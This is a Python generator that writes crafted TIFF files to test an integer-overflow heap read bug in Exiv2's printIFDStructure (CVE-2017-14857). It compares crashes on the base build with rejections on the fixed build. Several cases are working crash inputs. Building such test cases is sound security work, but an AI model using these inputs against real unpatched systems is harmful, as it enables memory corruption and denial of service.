#!/usr/bin/env python3
"""Generate crafted little-endian TIFF files that probe the size*count
integer-overflow invariant of Exiv2::Image::printIFDStructure (src/image.cpp)
for exiv2.cve-2017-14857.

Usage: python3 bktovfl_make_cases.py OUTDIR

Each case file is a minimal TIFF: the 8-byte header ("II*\\0" plus a 4-byte
LE offset 8 to IFD0), an IFD0 at offset 8 holding exactly one 12-byte entry
(tag, type, count, value/offset) with a 2-byte entry count before it and a
4-byte next-IFD offset 0 after it, and a data region filled to FSIZE bytes.
The one entry's type and count are varied to drive printIFDStructure's
per-entry buffer size

    allocate = (long long) (size*count + pad + 20)      // base, overflows in uint32
    allocate = (long long) size*count + pad + 20        // fixed, 64-bit

and the number of bytes the entry's out-of-line read requests,
count*size (uint32). The data region holds FSIZE-DATA_OFF bytes after the
entry's offset DATA_OFF, so an out-of-line read of a wrapped-huge length
copies file bytes into an undersized buffer.

OUTDIR/MANIFEST has one line per case: name type count valoff fsize.
The predictions are derived from this MANIFEST by bktovfl_predictions.py;
the generator writes no prediction itself.
"""
import struct
import sys
from pathlib import Path

FSIZE = 2048
DATA_OFF = 512

# name, tiff type id, count, inline (True -> value stored inline, no offset)
CASES = [
    # in-bounds, out-of-line read fits the buffer: no crash on any build
    ("inbounds_ascii", 2, 10),
    ("inbounds_short", 3, 8),
    ("inbounds_long", 4, 100),
    # large count without 32-bit wrap: Error 57 rejects on both builds
    ("guard_long", 4, 0x10000),
    ("guard_rational", 5, 0x8000),
    # wrap makes count*size (uint32) 0, so no out-of-line read on the base
    # (no crash); the fixed build's 64-bit allocate exceeds io.size and it
    # throws Error 57 instead, so the printed output differs on crafted input
    ("wrapnocrash_short", 3, 0x80000000),
    # 32-bit wrap to a tiny allocate with a huge out-of-line read: crash on
    # the base, Error 57 on the fixed build
    ("crash_byte", 1, 0xFFFFFFFF),
    ("crash_ascii", 2, 0xFFFFFFFF),
    ("crash_short", 3, 0x7FFFFFFF),
    ("crash_long", 4, 0x3FFFFFFF),
    ("crash_rational", 5, 0x1FFFFFFF),
]

TAG = 0x8649  # a tag that triggers no recursion/IPTC/MakerNote branch


def type_size(t):
    if t in (1, 2, 6, 7):
        return 1
    if t in (3, 8):
        return 2
    if t in (4, 9, 11, 13):
        return 4
    if t in (5, 10, 12):
        return 8
    return 1


def make_tiff(t, count, valoff):
    buf = bytearray(FSIZE)
    buf[0:4] = b"II*\x00"
    struct.pack_into("<I", buf, 4, 8)          # IFD0 at offset 8
    struct.pack_into("<H", buf, 8, 1)          # one entry
    struct.pack_into("<HHII", buf, 10, TAG, t, count, valoff)
    struct.pack_into("<I", buf, 22, 0)         # next IFD = 0
    # fill the data region with a visible pattern
    for i in range(DATA_OFF, FSIZE):
        buf[i] = 0x41 + (i % 26)
    return bytes(buf)


def main():
    out = Path(sys.argv[1])
    out.mkdir(parents=True, exist_ok=True)
    manifest = []
    for name, t, count in CASES:
        size = type_size(t)
        prod32 = (size * count) & 0xFFFFFFFF
        # value field: out-of-line pointer when count*size (uint32) > 4, else
        # inline (unused by the read path); point at the data region
        valoff = DATA_OFF if prod32 > 4 else 0x41424344
        data = make_tiff(t, count, valoff)
        (out / f"{name}.tif").write_bytes(data)
        manifest.append(f"{name} {t} {count} {valoff} {FSIZE}")
    (out / "MANIFEST").write_text("\n".join(manifest) + "\n")
    print(f"wrote {len(CASES)} cases to {out}")


if __name__ == "__main__":
    main()
